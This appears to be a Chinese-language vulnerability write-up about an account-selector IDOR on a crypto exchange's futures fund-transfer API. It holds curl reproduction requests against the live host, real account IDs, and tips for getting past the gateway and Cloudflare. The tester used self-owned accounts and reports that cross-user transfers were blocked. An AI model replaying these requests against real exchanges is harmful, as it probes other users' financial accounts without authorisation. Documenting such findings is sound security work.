# future-u 合约资金划转：按客户端 userId 解析账户（账户选择器 IDOR）

## 结论一句话
`POST /v1/future-u/user/balance/fund/transfer` 只要求任意普通用户 token，但"操作哪个合约账户"由 query 参数 `userId` 决定，且该参数未与 token 绑定 —— 可以用 A 的 token 让服务端进入 B 的账户上下文做业务校验；真正的跨用户资金写入被 `userId` 与 `inAccount/outAccount` 归属一致性二次校验拦下。

## 前置条件
1. 任一普通用户 accessToken（accountLevel=1 即可），`Authorization: Bearer <JWT>`。
2. 直连 `https://app.bitradex.ai` 源站（走 www 前置部分路径 444）。
3. 请求头：移动端 UA + `Authorization: Bearer` + `device: app` + `lang: en`；
   **不要带 `user-id` / `account-id` 头**（网关对非空 user-id 统一 499 Illegal request）。
4. 两个自控 uid 用于状态差分（本例 A=84026530883，B=84030357024）。
5. 限速 ≥3s/请求；amount 取极小值（如 0.00000001 usdt），只做业务校验不追求成交。

## 关键参数语义
| 参数 | 位置 | 含义 |
|---|---|---|
| `userId` | query | 决定服务端按哪个用户的合约账户做校验（**未绑 token**） |
| `inAccount` / `outAccount` | query | 合约账户 accountId（雪花串，非 uid） |
| `amount` / `coin` | query | 金额与币种 |

> 注意：`inAccount`/`outAccount` 一般是 accountId，但实测传 uid 也会被当作 accountId 进入归属校验，可用于观察校验分支。

## 复现步骤（token 用 A，B 为对比账户）

### 0) 负向对照：无 token
```bash
curl -sk --noproxy '*' -A '<MOBILE_UA>' -X POST \
  'https://app.bitradex.ai/v1/future-u/user/balance/fund/transfer?amount=0.00000001&coin=usdt&inAccount=<A_ACC1>&outAccount=<A_ACC2>&userId=<A_UID>'
# 预期 401 / Token expire. —— 证明需要登录态
```

### 1) 基线：A 的合约账户已开通
```bash
curl -sk --noproxy '*' -A '<MOBILE_UA>' -X POST \
  -H 'Authorization: Bearer <A_TOKEN>' -H 'device: app' -H 'lang: en' \
  'https://app.bitradex.ai/v1/future-u/user/balance/fund/transfer?amount=0.00000001&coin=usdt&inAccount=999999999999999796&outAccount=999999999999999797&userId=84026530883'
# HTTP 200 {"code":1,"msgInfo":{"code":"please_open_the_contract"}}
```

### 2) 同一 token，仅把 userId 改成 B（B 未开通合约）
```bash
# 其余完全同 1)，只改 userId=84030357024
# HTTP 200 {"code":1,"msgInfo":{"code":"contract_not_open"}}
```
判据：**同一 token、同一账户对，仅 userId 变化 → 错误码变化** ⇒ 账户解析来自客户端参数，而非 token 身份。

### 3) 用 B 的本人 token 免 2FA 开通合约账户（状态变量）
```bash
curl -sk --noproxy '*' -A '<MOBILE_UA>' -X POST \
  -H 'Authorization: Bearer <B_TOKEN>' -H 'device: app' -H 'lang: en' \
  'https://app.bitradex.ai/v1/future-u/user/account/open'
# HTTP 200 {"code":0,"data":true}
```
附带结论：`/v1/future-u/user/account/open` 无需 2FA、一次请求即可为本人开通合约账户。

### 4) 翻转验证：重放第 2 步完全相同的请求
```bash
# 仍是 A 的 token，userId=84030357024
# HTTP 200 {"code":1,"msgInfo":{"code":"please_open_the_contract"}}
```
判据：响应随 **B 的账户状态** 变化 ⇒ 服务端确实按参数指定的用户解析了合约账户。

### 5) 反向进入他人账户上下文
```bash
curl -sk --noproxy '*' -A '<MOBILE_UA>' -X POST \
  -H 'Authorization: Bearer <B_TOKEN>' -H 'device: app' -H 'lang: en' \
  'https://app.bitradex.ai/v1/future-u/user/balance/fund/transfer?amount=0.00000001&coin=usdt&inAccount=84026530883&outAccount=84026530883&userId=84026530883'
# HTTP 200 {"code":1,"msgInfo":{"code":"same_account_cant_transfer"}}
```
说明：B 的 token + A 的 userId/accountId 进入了 A 的账户上下文并命中"同账户不可划转"业务校验。

### 6) 影响上限：跨用户组合被二次校验拦截
```bash
curl -sk --noproxy '*' -A '<MOBILE_UA>' -X POST \
  -H 'Authorization: Bearer <B_TOKEN>' -H 'device: app' -H 'lang: en' \
  'https://app.bitradex.ai/v1/future-u/user/balance/fund/transfer?amount=0.00000001&coin=usdt&inAccount=84026530883&outAccount=84030357024&userId=84026530883'
# HTTP 200 {"code":1,"msgInfo":{"code":"user_and_account_do_not_match"}}
```
⇒ 服务端另有 `userId ↔ inAccount/outAccount` 归属一致性校验，**未取得跨用户资金写入**。两自控账户余额均为 0，全程零资金变动。

## 错误码速查
| msgInfo.code | 含义 / 判据 |
|---|---|
| `please_open_the_contract` | 目标用户（userId 指定）合约账户已开通，进入后续校验 |
| `contract_not_open` | 目标用户合约账户未开通 |
| `same_account_cant_transfer` | 进入他人账户上下文后命中同账户划转限制 |
| `user_and_account_do_not_match` | userId 与账户归属不一致 → 跨用户写入被拦 |

## 失败时的常见原因
- 缺移动端 UA → Cloudflare 456；走 www 前置 → 444。
- 带 `user-id` / `account-id` 头 → 网关 499 Illegal request。
- `amount`/`coin` 与账户状态不符时先报余额/币种类错误，掩盖本次判据。
- 只用单个账户无法做状态差分，会误判为"参数被忽略"。

## 复用价值
同类交易所合约/资金服务的审计口径：**先做"同 token 换 userId"的响应差分**判断账户选择器是否绑定身份；再用目标账户状态（开通/未开通、余额有无）翻转验证；最后用 inAccount/outAccount 归属组合测二次校验边界，明确"可验证但不可落资金"的上限，避免夸大报告。
